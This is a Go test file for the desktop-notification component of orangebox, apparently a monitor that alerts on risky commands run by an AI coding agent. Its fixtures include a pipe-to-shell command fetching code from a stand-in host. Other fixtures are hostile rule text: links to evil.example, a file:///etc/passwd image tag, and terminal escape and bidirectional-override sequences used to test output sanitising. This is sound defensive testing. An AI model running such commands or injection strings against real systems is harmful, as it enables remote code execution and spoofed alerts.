package notify

import (
	"context"
	"encoding/json"
	"errors"
	"log"
	"net"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/segfaultpw/orangebox/internal/detect"
)

const waitLimit = 10 * time.Second

type syncBuffer struct {
	mu  sync.Mutex
	buf strings.Builder
}

func (b *syncBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.Write(p)
}

func (b *syncBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.String()
}

type shown struct {
	title, body string
	critical    bool
}

type fakeSender struct {
	mu    sync.Mutex
	got   []shown
	fails int
}

func (f *fakeSender) Notify(title, body string, critical bool) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fails > 0 {
		f.fails--
		return errors.New("no notification service")
	}
	f.got = append(f.got, shown{title, body, critical})
	return nil
}

func (f *fakeSender) shown() []shown {
	f.mu.Lock()
	defer f.mu.Unlock()
	return append([]shown(nil), f.got...)
}

func waitFor(t *testing.T, what string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(waitLimit)
	for !cond() {
		if time.Now().After(deadline) {
			t.Fatalf("timed out waiting for %s", what)
		}
		time.Sleep(5 * time.Millisecond)
	}
}

// fakeDaemon listens where the daemon's alerts socket would be and hands
// out the connections it accepts.
type fakeDaemon struct {
	t     *testing.T
	path  string
	l     *net.UnixListener
	conns chan *net.UnixConn
}

func socketPath(t *testing.T) string {
	t.Helper()
	dir, err := os.MkdirTemp("", "obxn")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(dir) })
	return filepath.Join(dir, "alerts.sock")
}

func listenAt(t *testing.T, path string) *fakeDaemon {
	t.Helper()
	l, err := net.ListenUnix("unix", &net.UnixAddr{Name: path, Net: "unix"})
	if err != nil {
		t.Fatal(err)
	}
	f := &fakeDaemon{t: t, path: path, l: l, conns: make(chan *net.UnixConn, 8)}
	go func() {
		for {
			c, err := l.AcceptUnix()
			if err != nil {
				return
			}
			f.conns <- c
		}
	}()
	t.Cleanup(f.close)
	return f
}

func (f *fakeDaemon) close() { _ = f.l.Close() }

func (f *fakeDaemon) accept() *net.UnixConn {
	f.t.Helper()
	select {
	case c := <-f.conns:
		f.t.Cleanup(func() { _ = c.Close() })
		return c
	case <-time.After(waitLimit):
		f.t.Fatal("the notifier did not connect")
		return nil
	}
}

func sendAlert(t *testing.T, c net.Conn, a Alert) {
	t.Helper()
	b, err := json.Marshal(a)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := c.Write(append(b, '\n')); err != nil {
		t.Fatal(err)
	}
}

type runner struct {
	cancel context.CancelFunc
	errc   chan error
	logs   *syncBuffer
}

func startRun(t *testing.T, o Options) *runner {
	t.Helper()
	ctx, cancel := context.WithCancel(context.Background())
	r := &runner{cancel: cancel, errc: make(chan error, 1), logs: &syncBuffer{}}
	o.Log = log.New(r.logs, "orangebox notify: ", 0)
	go func() { r.errc <- RunOptions(ctx, o) }()
	t.Cleanup(func() { r.stop(t) })
	return r
}

func (r *runner) stop(t *testing.T) {
	t.Helper()
	r.cancel()
	select {
	case err, ok := <-r.errc:
		if ok && err != nil {
			t.Errorf("Run returned %v", err)
		}
		close(r.errc)
	case <-time.After(waitLimit):
		t.Fatal("Run did not return after its context ended")
	}
}

func TestNotifyFiltersAndFormats(t *testing.T) {
	path := socketPath(t)
	fd := listenAt(t, path)
	s := &fakeSender{}
	startRun(t, Options{Socket: path, Min: detect.High, Sender: s, Dedup: 400 * time.Millisecond})
	c := fd.accept()

	full := Alert{
		Seq: 10, TS: "2026-12-20T10:00:00Z", SessionID: "s1", CWD: "/home/dev/<proj>", ToolName: "Bash",
		Summary: "curl https://x.example/a?b=1&c=2 | sh\x1b[2J\r\n<b>bold</b>",
		Finding: detect.Finding{Rule: "pipe-to-shell", Severity: detect.High, Message: "pipeline output is run by sh\u202e", Ref: 9},
		Count:   1,
	}
	sendAlert(t, c, Alert{Seq: 1, SessionID: "s1", Finding: detect.Finding{Rule: "sudo-use", Severity: detect.Low}})
	sendAlert(t, c, Alert{Seq: 2, SessionID: "s1", Finding: detect.Finding{Rule: "raw-ip-url", Severity: detect.Medium}})
	sendAlert(t, c, full)
	sendAlert(t, c, Alert{Seq: 11, SessionID: "s1", Finding: detect.Finding{Rule: "oversight-tamper", Severity: detect.Critical, Message: "touches /etc/orangebox"}})
	waitFor(t, "two notifications", func() bool { return len(s.shown()) == 2 })
	got := s.shown()
	want := []shown{
		{
			title: "orangebox: high pipe-to-shell",
			body: "pipeline output is run by sh\\u202e\n" +
				"curl https://x.example/a?b=1&amp;c=2 | sh\\u001b[2J\\r\\n&lt;b&gt;bold&lt;/b&gt;\n" +
				"/home/dev/&lt;proj&gt;\n" +
				"orangebox show 9",
			critical: false,
		},
		{title: "orangebox: critical oversight-tamper", body: "touches /etc/orangebox", critical: true},
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("notifications:\n%+v\nwant\n%+v", got, want)
	}

	// Once the window of those two has passed, repeats of a rule in a
	// session collapse into one notification with a count when the window
	// ends; a critical one is shown at once all the same.
	time.Sleep(600 * time.Millisecond)
	for i := uint64(20); i < 23; i++ {
		a := full
		a.Seq = i
		sendAlert(t, c, a)
	}
	for i, msg := range []string{"again", "and again"} {
		sendAlert(t, c, Alert{Seq: uint64(30 + i), SessionID: "s1", Finding: detect.Finding{Rule: "oversight-tamper", Severity: detect.Critical, Message: msg}})
	}
	waitFor(t, "the first of the repeats and both critical alerts", func() bool { return len(s.shown()) == 5 })
	got = s.shown()
	if got[2].body != want[0].body || got[3].body != "again" || got[4].body != "and again" || !got[4].critical {
		t.Fatalf("notifications = %+v", got[2:])
	}
	waitFor(t, "the summaries", func() bool { return len(s.shown()) == 7 })
	// A summary is the newest alert of its group, with the count in the
	// title: the first was shown already, and what followed it is what the
	// owner has not seen.
	got = s.shown()[5:]
	wantSummaries := []shown{
		{title: "orangebox: high pipe-to-shell (x3)", body: want[0].body},
		{title: "orangebox: critical oversight-tamper (x2)", body: "and again", critical: true},
	}
	if !reflect.DeepEqual(got, wantSummaries) {
		t.Fatalf("summaries = %+v\nwant %+v", got, wantSummaries)
	}
}

// TestFormatNamesTheEntry: a notification holds the head of a command at
// most, so its last line is the command that prints the entry whole.
func TestFormatNamesTheEntry(t *testing.T) {
	long := strings.Repeat("x", 4000)
	_, body := format(Alert{
		CWD: "/home/dev/proj", Summary: long,
		Finding: detect.Finding{Rule: "pipe-to-shell", Severity: detect.High, Message: long, Ref: 18446744073709551615},
	})
	parts := strings.Split(body, "\n")
	if len(parts) != 4 || parts[3] != "orangebox show 18446744073709551615" || len(body) > bodyMax {
		t.Fatalf("body of %d bytes ends in %q", len(body), parts[len(parts)-1])
	}
	// A finding of the daemon's own is about no entry.
	if _, body := format(Alert{Finding: detect.Finding{Rule: "intake-flood", Severity: detect.High, Message: "m"}}); body != "m" {
		t.Fatalf("body = %q", body)
	}
}

func TestFormatBoundsTitleAndBody(t *testing.T) {
	long := strings.Repeat("<&>\u00e9", 400)
	title, body := format(Alert{
		SessionID: "s", CWD: "/home/dev/proj", Summary: long, Count: 12,
		Finding: detect.Finding{Rule: "rule<&>" + long, Severity: detect.Critical, Message: long},
	})
	if len(title) > titleMax || !utf8.ValidString(title) || strings.ContainsAny(title, "<&>") {
		t.Fatalf("title %d bytes: %q", len(title), title)
	}
	if !strings.HasPrefix(title, "orangebox: critical rule") || !strings.HasSuffix(title, " (x12)") {
		t.Fatalf("title = %q, want the count kept at its end", title)
	}
	if len(body) > bodyMax || !utf8.ValidString(body) || strings.ContainsAny(body, "<>") {
		t.Fatalf("body %d bytes: %q", len(body), body)
	}
	parts := strings.Split(body, "\n")
	// A long message and a long summary leave the directory its place.
	if len(parts) != 3 || parts[2] != "/home/dev/proj" {
		t.Fatalf("body parts %q", parts)
	}
	for _, p := range parts {
		if len(p) > bodyPartMax {
			t.Fatalf("part of %d bytes", len(p))
		}
		if i := strings.LastIndexByte(p, '&'); i >= 0 && !strings.Contains(p[i:], ";") {
			t.Fatalf("part ends in a cut entity: %q", p[i:])
		}
	}
	for _, r := range body {
		if r != '\n' && (r < 0x20 || r == 0x7f) {
			t.Fatalf("body holds a control character %q", r)
		}
	}
}

func TestFormatNeutralisesHostileRuleText(t *testing.T) {
	for _, rule := range []string{
		`<a href="https://evil.example/">click</a>`,
		`<img src="file:///etc/passwd">`,
		"\x1b]8;;https://evil.example/\x1b\\link\x1b]8;;\x1b\\",
		"x\x07\x9b2J\u202ey",
	} {
		title, body := format(Alert{Finding: detect.Finding{Rule: rule, Severity: detect.High, Message: rule}})
		if strings.ContainsAny(title, "<>&\x1b\x07\u202e") || strings.ContainsRune(title, 0x9b) {
			t.Errorf("%q: title %q", rule, title)
		}
		if strings.ContainsAny(body, "<>\x1b\x07\u202e") || strings.ContainsRune(body, 0x9b) {
			t.Errorf("%q: body %q", rule, body)
		}
		if !strings.HasPrefix(title, "orangebox: high ") {
			t.Errorf("%q: title %q", rule, title)
		}
	}
	title, _ := format(Alert{Finding: detect.Finding{Rule: "\x1b]8;;https://evil.example/\x1b\\link", Severity: detect.High}})
	if title != `orangebox: high \u001b]8;;https://evil.example/\u001b\link` {
		t.Fatalf("title = %q", title)
	}
}

func TestNotifyReconnectsAfterDaemonRestart(t *testing.T) {
	path := socketPath(t)
	s := &fakeSender{}
	// The notifier starts before the daemon.
	r := startRun(t, Options{Socket: path, Min: detect.High, Sender: s})
	time.Sleep(300 * time.Millisecond)
	fd := listenAt(t, path)
	c := fd.accept()
	sendAlert(t, c, Alert{Seq: 1, SessionID: "a", Finding: detect.Finding{Rule: "r1", Severity: detect.High, Message: "first"}})
	waitFor(t, "the first notification", func() bool { return len(s.shown()) == 1 })

	// The daemon stops, and starts again a little later.
	_ = c.Close()
	fd.close()
	if err := os.Remove(path); err != nil && !errors.Is(err, os.ErrNotExist) {
		t.Fatal(err)
	}
	time.Sleep(300 * time.Millisecond)
	fd = listenAt(t, path)
	c = fd.accept()
	sendAlert(t, c, Alert{Seq: 2, SessionID: "a", Finding: detect.Finding{Rule: "r2", Severity: detect.High, Message: "second"}})
	waitFor(t, "the second notification", func() bool { return len(s.shown()) == 2 })
	if got := s.shown()[1].body; got != "second" {
		t.Fatalf("second notification body = %q", got)
	}
	logs := r.logs.String()
	for line, want := range map[string]int{"cannot connect to " + path: 1, "lost the connection to " + path: 1, "connected to " + path + "\n": 2} {
		if n := strings.Count(logs, line); n != want {
			t.Fatalf("%d lines with %q, want %d: %q", n, line, want, logs)
		}
	}
}

func TestNotifyBacksOffWhenTheDaemonClosesAtOnce(t *testing.T) {
	path := socketPath(t)
	fd := listenAt(t, path)
	startRun(t, Options{Socket: path, Min: detect.High, Sender: &fakeSender{}})
	n := 0
	deadline := time.After(2500 * time.Millisecond)
	for done := false; !done; {
		select {
		case c := <-fd.conns:
			n++
			_ = c.Close()
		case <-deadline:
			done = true
		}
	}
	// At once, after 1 s and after 3 s: two within 2.5 s.
	if n != 2 {
		t.Fatalf("%d connections in 2.5 s from a daemon that closes each at once, want 2", n)
	}
}

func TestNotifyKeepsTheConnectionWhileNotificationsFail(t *testing.T) {
	path := socketPath(t)
	fd := listenAt(t, path)
	s := &fakeSender{fails: 3}
	r := startRun(t, Options{Socket: path, Min: detect.Info, Sender: s, Dedup: 0})
	c := fd.accept()
	for i := uint64(1); i <= 4; i++ {
		sendAlert(t, c, Alert{Seq: i, SessionID: "s", Finding: detect.Finding{Rule: "r", Severity: detect.High, Message: "m"}})
	}
	waitFor(t, "a notification once the service is back", func() bool { return len(s.shown()) == 1 })
	logs := r.logs.String()
	if n := strings.Count(logs, "desktop notification failed"); n != 1 {
		t.Fatalf("%d failure lines, want 1: %q", n, logs)
	}
	if !strings.Contains(logs, "desktop notifications work again") {
		t.Fatalf("no recovery line: %q", logs)
	}
	// The connection is still the first one.
	select {
	case extra := <-fd.conns:
		_ = extra.Close()
		t.Fatal("the notifier reconnected because notifications failed")
	default:
	}
}

func TestNotifyIgnoresLinesThatAreNotAlerts(t *testing.T) {
	path := socketPath(t)
	fd := listenAt(t, path)
	s := &fakeSender{}
	r := startRun(t, Options{Socket: path, Min: detect.Info, Sender: s})
	c := fd.accept()
	if _, err := c.Write([]byte("not json\n{\"finding\":{\"severity\":\"urgent\"}}\n")); err != nil {
		t.Fatal(err)
	}
	sendAlert(t, c, Alert{Seq: 3, SessionID: "s", Finding: detect.Finding{Rule: "r", Severity: detect.Low, Message: "ok"}})
	waitFor(t, "the valid alert", func() bool { return len(s.shown()) == 1 })
	if n := strings.Count(r.logs.String(), "ignored"); n != 1 {
		t.Fatalf("log = %q, want one line about ignored input", r.logs.String())
	}
}

func TestRunWithoutSenderFails(t *testing.T) {
	if err := RunOptions(context.Background(), Options{Socket: "x"}); err == nil {
		t.Fatal("RunOptions without a sender returned nil")
	}
}

func TestRetryingSender(t *testing.T) {
	calls := 0
	inner := &fakeSender{}
	s := Retrying(func() (Sender, error) {
		calls++
		if calls < 3 {
			return nil, errors.New("no bus")
		}
		return inner, nil
	})
	for i := range 2 {
		if err := s.Notify("t", "b", false); err == nil {
			t.Fatalf("attempt %d succeeded without a bus", i)
		}
	}
	for range 2 {
		if err := s.Notify("t", "b", true); err != nil {
			t.Fatal(err)
		}
	}
	if calls != 3 || len(inner.shown()) != 2 {
		t.Fatalf("connect called %d times, %d shown", calls, len(inner.shown()))
	}
}

func TestNotifyReconnectsAfterAnOverlongLine(t *testing.T) {
	path := socketPath(t)
	fd := listenAt(t, path)
	s := &fakeSender{}
	r := startRun(t, Options{Socket: path, Min: detect.High, Sender: s})
	c := fd.accept()
	go func() { _, _ = c.Write(append([]byte(strings.Repeat("x", lineMax+10)), '\n')) }()
	// The notifier closes the connection that sent it, and connects again.
	c2 := fd.accept()
	sendAlert(t, c2, Alert{Seq: 2, Finding: detect.Finding{Rule: "r", Severity: detect.High, Message: "after"}})
	waitFor(t, "the alert on the new connection", func() bool { return len(s.shown()) == 1 })
	if !strings.Contains(r.logs.String(), "lost the connection to "+path+": bufio.Scanner: token too long") {
		t.Fatalf("log = %q", r.logs.String())
	}
}

// TestNotifySaysWhenAConnectionIsClosedUnused: the daemon sends nothing
// when it refuses a subscriber, and a daemon that restarts closes its
// connections just the same, so the notifier says what it saw and names
// the refusal only as what a repeat may mean.
func TestNotifySaysWhenAConnectionIsClosedUnused(t *testing.T) {
	path := socketPath(t)
	fd := listenAt(t, path)
	r := startRun(t, Options{Socket: path, Min: detect.High, Sender: &fakeSender{}})
	// Two refusals, then a connection that is kept.
	for range 2 {
		_ = fd.accept().Close()
	}
	c := fd.accept()
	sendAlert(t, c, Alert{Seq: 1, Finding: detect.Finding{Rule: "r", Severity: detect.Info}})
	waitFor(t, "the connection to be announced", func() bool { return strings.Contains(r.logs.String(), "connected to ") })
	logs := r.logs.String()
	if n := strings.Count(logs, path+": the daemon closed the connection before sending anything; if this repeats, too many subscribers may be attached: check orangebox status"); n != 1 {
		t.Fatalf("%d lines for the closed connections, want one for the streak: %q", n, logs)
	}
	if strings.Contains(logs, "refused") {
		t.Fatalf("a connection the daemon closed was called refused: %q", logs)
	}
	if strings.Contains(logs, "lost the connection") || strings.Count(logs, "connected to ") != 1 {
		t.Fatalf("a connection closed unused was told as a lost one: %q", logs)
	}
}
